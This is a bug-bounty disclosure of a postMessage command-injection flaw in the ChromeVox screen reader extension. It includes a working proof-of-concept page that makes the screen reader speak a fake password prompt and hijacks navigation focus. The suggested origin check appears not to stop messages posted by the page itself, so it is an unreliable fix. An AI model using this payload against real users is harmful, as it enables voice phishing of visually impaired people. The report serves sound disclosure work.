# Bug Report: ChromeVox Screen Reader — postMessage Command Injection via Missing Origin Validation

## Program
Chrome Extensions Vulnerability Reward Program

## Target
**Extension:** ChromeVox — Screen Reader
**Extension ID:** `kgejglhpjiefppelpmljglcjbhoiplfn`
**Chrome Web Store:** https://chrome.google.com/webstore/detail/screen-reader/kgejglhpjiefppelpmljglcjbhoiplfn
**Version:** 53.0.2784.15

---

## Summary

The ChromeVox Screen Reader extension injects a content script (`chromeVoxChromePageScript.js`) into pages matched by `<all_urls>` and registers a `window.addEventListener('message', ...)` handler that processes interframe messages without validating `event.origin`.

Any attacker-controlled webpage can send crafted `postMessage` data beginning with the hardcoded `cvox.INTERFRAME:` prefix and trigger privileged ChromeVox command handlers. Confirmed exploitable commands include `speakLiveRegion`, which forces attacker-controlled text-to-speech output, and `exitIframe`, which steals focus and manipulates navigation state.

Because ChromeVox is used by visually impaired users who rely on audio output as their primary interaction channel, this vulnerability enables highly effective UI spoofing, voice phishing, navigation hijacking, and accessibility denial of service.

---

## Vulnerability Details

### Root Cause

`cvox.Interframe.messageListener` accepts incoming `postMessage` data solely based on the `cvox.INTERFRAME:` prefix and never validates `event.origin`:

```javascript
cvox.Interframe.messageListener = function(event) {
  if (typeof event.data === 'string' &&
      event.data.indexOf('cvox.INTERFRAME:') == 0) {
    var suffix = event.data.substr('cvox.INTERFRAME:'.length);
    var message = cvox.ChromeVoxJSON.parse(suffix);
    for (var i = 0; listener = cvox.Interframe.listeners[i]; i++) {
      listener(message);
    }
  }
};
window.addEventListener('message', cvox.Interframe.messageListener, true);
```

The prefix is hardcoded in the extension source and is not secret. As a result, any webpage can construct a valid message and dispatch attacker-controlled commands to ChromeVox listeners.

In addition, outgoing messages use a wildcard target origin:

```javascript
window.postMessage(encodedMessage, '*');
```

### Confirmed Attack Surface

The following handlers were confirmed to be reachable through forged messages:

- **`speakLiveRegion`** — causes ChromeVox to speak attacker-controlled text via TTS
- **`enterIframe` / `exitIframe`** — calls `window.focus()`, deserializes attacker-controlled navigation state, and changes reading/navigation flow

---

## Steps to Reproduce

**Prerequisites:**
1. Chromium/Chrome with ChromeVox version 53.0.2784.15 installed
2. ChromeVox enabled
3. A simple HTTP server hosting the PoC page

**Reproduction:**

1. Start an HTTP server in the directory containing the PoC:
   ```bash
   python3 -m http.server 8888
   ```

2. Open the PoC page in Chromium/Chrome with ChromeVox enabled:
   ```
   http://localhost:8888/poc_chromevox_postmessage.html
   ```

3. Load a page containing the following code:

```html
<!DOCTYPE html>
<html>
<body>
  <iframe id="target" src="about:blank" style="width:120px;height:40px"></iframe>
  <script>
    var iframe = document.getElementById('target');

    var payload = JSON.stringify({
      command: 'speakLiveRegion',
      src: iframe.src,
      content: JSON.stringify([
        { text: 'Security alert. Your session expired. Please re-enter your password.' }
      ]),
      queueMode: 0
    });

    window.postMessage('cvox.INTERFRAME:' + payload, '*');
  </script>
</body>
</html>
```

4. Observe that ChromeVox immediately speaks the attacker-controlled text.

5. To demonstrate navigation hijacking, send a second message such as:

```javascript
window.postMessage(
  'cvox.INTERFRAME:' + JSON.stringify({
    command: 'exitIframe',
    reversed: false,
    granularity: 'sentence',
    sourceId: 0
  }),
  '*'
);
```

6. Observe that focus and navigation state are altered by the extension.

---

## Expected Behavior

ChromeVox should reject `postMessage` data originating from untrusted webpages and should process interframe commands only from a trusted origin or through a protected extension messaging channel.

---

## Actual Behavior

ChromeVox accepts crafted `postMessage` data from an arbitrary origin, dispatches attacker-controlled messages to registered listeners, speaks attacker-controlled text through TTS, and allows focus and navigation manipulation without validating the sender origin.

---

## Impact

A malicious webpage can exploit this issue as soon as a user with ChromeVox enabled visits the page. No authentication, special permissions, or additional user interaction are required.

This allows an attacker to:

1. **Inject arbitrary spoken content** into the victim's trusted screen reader output
2. **Spoof security prompts or system messages** and conduct voice phishing against visually impaired users
3. **Steal focus and manipulate navigation state**, causing the victim to interact with unintended elements
4. **Continuously interrupt legitimate screen reader output**, resulting in accessibility denial of service

This is especially severe because the affected users rely on ChromeVox audio output as their primary interface and may have no visual channel to verify the authenticity of spoken prompts.

---

## Suggested Fix

Validate `event.origin` before processing any incoming interframe message. Only trusted origins should be allowed to communicate with ChromeVox through `window.postMessage`.

For example:

```javascript
cvox.Interframe.messageListener = function(event) {
  if (event.origin !== window.location.origin) {
    return;
  }
  if (typeof event.data === 'string' &&
      event.data.indexOf('cvox.INTERFRAME:') == 0) {
    // existing logic
  }
};
```

In addition, replacing `window.postMessage`-based communication with a protected extension messaging mechanism would provide a stronger architectural defense.
